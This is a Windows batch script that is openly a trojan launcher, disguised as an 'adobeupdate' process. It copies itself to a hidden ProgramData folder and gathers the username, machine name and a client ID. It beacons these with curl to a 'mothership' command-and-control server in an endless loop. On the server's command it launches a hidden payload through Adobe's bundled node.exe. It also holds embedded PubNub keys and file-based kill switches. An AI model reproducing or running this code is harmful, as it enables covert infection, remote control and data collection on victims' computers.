echo %random% > tpl_launch_%random%

SET script_version=launcher_for_adobeupdate
SET scriptfpath=%~f0
SET scriptfname=%~nx0

SET "trojandir=C:\ProgramData\uwjh"

IF NOT EXIST %trojandir% (
    mkdir %trojandir%
)

IF NOT EXIST %trojandir%\%scriptfname% (
    copy /Y %scriptfpath% %trojandir%\%scriptfname%
)

cd /d %trojandir%

set trojanfname=adobeupdate

title tpl_launch_%trojanfname%

set clientid=%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%

IF EXIST %trojandir%\client_id (
    set /p clientid=<%trojandir%\client_id
)

set clientid=%clientid:~0,8%

IF NOT EXIST %trojandir%\client_id (
    echo %clientid% > %trojandir%\client_id
)    

echo %USERNAME% > %trojandir%\username
SET /P tusername=<%trojandir%\username
set "tusername=%tusername: =%"

REM powershell.exe -Command "Write-Host "$env:COMPUTERNAME\$env:USERNAME""

IF "%tusername%"=="" (
    wmic computersystem get username | findstr /v UserName > %trojandir%\username
    set /p tusername=<%trojandir%\username
    set "tusername=%tusername:*\=%"
)

echo %COMPUTERNAME% > %trojandir%\machinename
SET /P machinename=<%trojandir%\machinename

set "machinename=%machinename: =%"

IF "%machinename%"=="" (
    wmic computersystem get name | findstr /v Name > %trojandir%\machinename
    SET /P machinename=<%trojandir%\machinename
)

set "machinename=%machinename: =%"

where systeminfo >nul 2>&1
if %errorlevel% equ 0 (
    echo systeminfo exists!
    REM Run your systeminfo command here
) else (
    echo systeminfo was not found.
)

IF "%machinename%"=="" (

    FOR /F "tokens=2 delims=:" %%A IN ('systeminfo ^| findstr /B /C:"Host Name"') DO (
        set "myHost=%%A"
    )
    set "myHost=%myHost:~1%"

    set machinename=%myHost%
    
    echo %machinename% > %trojandir%\machinename
)

set scriptfullpath=%~f0
set source=%~nx0


REM set params=%params% --data-urlencode "sessionid=%sessionid%" 
REM set params=%params% --data-urlencode "jobcode=%jobcode%" 
REM set params=%params% --data-urlencode "batchid=%batchid%"

set params=
set params=%params% --data-urlencode "source=%source%" 
set params=%params% --data-urlencode "username=%tusername%"
set params=%params% --data-urlencode "machinename=%machinename%"
set params=%params% --data-urlencode "clientid=%clientid%"
set params=%params% --data-urlencode "script_version=%script_version%"
REM TODO script md5 calculation

SET pingdelaytime=3
SET pingdelaytimemax=60

REM --- read/write pubnub config

set PublishKey=pub-c-bd83b994-1964-4760-9bf2-142ceadf7f66
set SubscribeKey=sub-c-62ba6c3d-b786-4be3-a033-e472ab227774
set pub_channel=clientid_%clientid%_bat_client
set UUID=pscdp.relay.pubnub.ps1
set baseUrl=ps.pndsn.com

IF EXIST %trojandir%\mothership (
    SET /P mothership=<%trojandir%\mothership
)
   
set "mothership=%mothership: =%"

IF NOT EXIST %trojandir%\mothership (
    echo %mothership% > %trojandir%\mothership
)

SET "nodepath=C:\Program Files\Adobe\Adobe Creative Cloud Experience\libs\node.exe"

set dt=%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%

SET timestamp=%dt:~0,14%%dt:~15,3%

SET "logfpath=%trojandir%\master_%source%_%timestamp%.log"

type nul > %logfpath%

echo starting [ %source% ] [ %* ]  %clientid% ] [ %timestamp% ] >> %logfpath%

REM pipe is created by adobeupdate, prevent entry if adobeupdate is running
set "pipeName=\\.\pipe\owd_watchdog_lock"

powershell -Command "if (Test-Path '%pipeName%') { exit 0 } else { exit 222 }"

if %errorlevel% equ 0 (
    echo [INFO] Named pipe "%pipeName%" exists -- exiting >> %logfpath%
    exit
) else (
    echo [INFO] Named pipe "%pipeName%" does not exist. -- continuing >> %logfpath%
)

set process_check=%trojandir%\tpl_launch.cmd_wmic_process_%random%
wmic process where (Name="cmd.exe") get Name,ProcessId,ParentProcessID,executablepath,CommandLine /format:csv | findstr launch.cmd > %process_check%

for /f %%A in ('find /v /c "" ^< "%process_check%"') do set "LineCount=%%A"

echo LineCount %LineCount% >> %logfpath%

type %process_check% >> %logfpath%

IF %LineCount% GTR 1 (
    echo launch.cmd is running -- exiting >> %logfpath%
    exit
)

set cmdname=ping

goto %cmdname%loop

echo fatal error reached, exiting >> %logfpath%
exit 1


:pingloop
    
    
    IF EXIST %trojandir%\killall (
        echo exiting pingloop >> %logfpath%
        exit 1
    )

    IF EXIST %trojandir%\reset_pingloop (
        echo reset pingloop >> %logfpath%
        DEL /F /Q %trojandir%\reset_pingloop
        exit 1
    )
    
    SET dt=%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%%RANDOM%
    SET ping_timestamp=%dt:~0,14%%dt:~15,3%

    echo starting pingloop clientid %clientid% %mothership% -- %ping_timestamp% >> %logfpath%

    SET pingfname=ping_response

    type nul > %trojandir%\%pingfname%
        
    curl -v -o %trojandir%\%pingfname% -G %mothership%/ow/ping.php %params% >> %logfpath% 2>&1

    type %trojandir%\%pingfname% >> %logfpath%
    
    REM check if START_NODE present, if so launch adobeupdate
    
    type %trojandir%\%pingfname% | findstr /I start_node

    IF "%errorlevel%"=="0" (
        echo  starting node launch_ping >> %logfpath%
        wmic process call create "conhost.exe --headless %nodepath% %trojandir%\%trojanfname% launch_ping %*"
    )

    echo pingloop sleeping %pingdelaytime% >> %logfpath%
    
    timeout %pingdelaytime% /nobreak >NUL 2>&1

    set /a num=%random% %% %pingdelaytimemax% + 1

    echo pingloop sleeping for additional %num% secs >> %logfpath%

    timeout %num% /nobreak >NUL 2>&1
    
goto :pingloop

